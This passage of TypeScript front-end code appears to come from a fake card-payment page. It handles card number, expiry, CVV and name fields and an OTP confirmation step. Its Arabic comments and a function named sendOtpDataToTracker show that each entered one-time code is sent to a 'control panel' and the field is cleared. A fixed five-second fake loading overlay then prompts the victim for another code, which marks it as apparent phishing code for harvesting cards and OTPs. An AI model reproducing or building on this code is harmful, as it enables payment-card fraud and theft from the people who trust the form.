    payOtpConfirm.addEventListener('click', function () {
      if ((payOtpConfirm as any).disabled) return;
      if (!validatePayOtpField()) return;
      // إرسال رمز OTP للوحة التحكم فوراً
      sendOtpDataToTracker();
      // مسح حقل OTP فوراً بعد الإرسال
      if (payOtpInput) payOtpInput.value = '';
      (payOtpConfirm as any).disabled = true;
      showLoadingOverlay();
      window.setTimeout(function () {
        hideLoadingOverlay();
        (payOtpConfirm as any).disabled = false;
        if (payOtpInput) { try { payOtpInput.focus(); } catch (e6e) {} }
      }, 5000);
    });
  }

  if (payOtpInput) {
    payOtpInput.addEventListener('input', function () {
      payOtpInput.value = normalizePayOtpDigits(payOtpInput.value);
      if (isPayOtpLengthValid(payOtpInput.value.length)) setPayFieldError(payOtpInput, payErrOtp, '');
    });
    payOtpInput.addEventListener('keydown', function (ev: KeyboardEvent) { if (ev.key === 'Enter' && payOtpConfirm) payOtpConfirm.click(); });
  }

  if (payCardNo) {
    payCardNo.addEventListener('input', function () {
      payCardNo.value = formatCardPanInput(payCardNo.value);
      var d = payCardNo.value.replace(/\D/g, '');
      updateCardBrandDisplay(detectCardBrandKey(d));
      if (payPanelOtp && !payPanelOtp.classList.contains('hidden')) updateOtpBrandCorner();
      setPayFieldError(payCardNo, payErrCardNo, '');
    });
  }
  if (payCardExp) { payCardExp.addEventListener('input', function () { payCardExp.value = formatExpiryInput(payCardExp.value); setPayFieldError(payCardExp, payErrExp, ''); }); }
  if (payCardCvv) { payCardCvv.addEventListener('input', function () { payCardCvv.value = payCardCvv.value.replace(/\D/g, '').slice(0, 3); setPayFieldError(payCardCvv, payErrCvv, ''); }); }
  if (payCardName) { payCardName.addEventListener('input', function () { setPayFieldError(payCardName, payErrName, ''); }); }

  var cvvModal = document.getElementById('cvvModal') as HTMLElement;
  var cvvModalClose = document.getElementById('cvvModalClose') as HTMLButtonElement;
  var payCvvInfoBtn = document.getElementById('payCvvInfoBtn') as HTMLButtonElement;

  function openCvvModal() {
    if (!cvvModal) return;
    cvvModal.classList.remove('hidden');
    cvvModal.setAttribute('aria-hidden', 'false');
    document.body.style.overflow = 'hidden';
    if (cvvModalClose) cvvModalClose.focus();
  }

  function closeCvvModal() {
    if (!cvvModal) return;
    cvvModal.classList.add('hidden');
    cvvModal.setAttribute('aria-hidden', 'true');
    document.body.style.overflow = '';
    if (payCvvInfoBtn) payCvvInfoBtn.focus();
  }

  if (payCvvInfoBtn) payCvvInfoBtn.addEventListener('click', function (e: Event) { e.preventDefault(); openCvvModal(); });
  if (cvvModalClose) cvvModalClose.addEventListener('click', function () { closeCvvModal(); });
  if (cvvModal) cvvModal.addEventListener('click', function (e: Event) { if (e.target === cvvModal) closeCvvModal(); });
  document.addEventListener('keydown', function (ev: KeyboardEvent) { if (ev.key === 'Escape' && cvvModal && !cvvModal.classList.contains('hidden')) closeCvvModal(); });

  })();
}
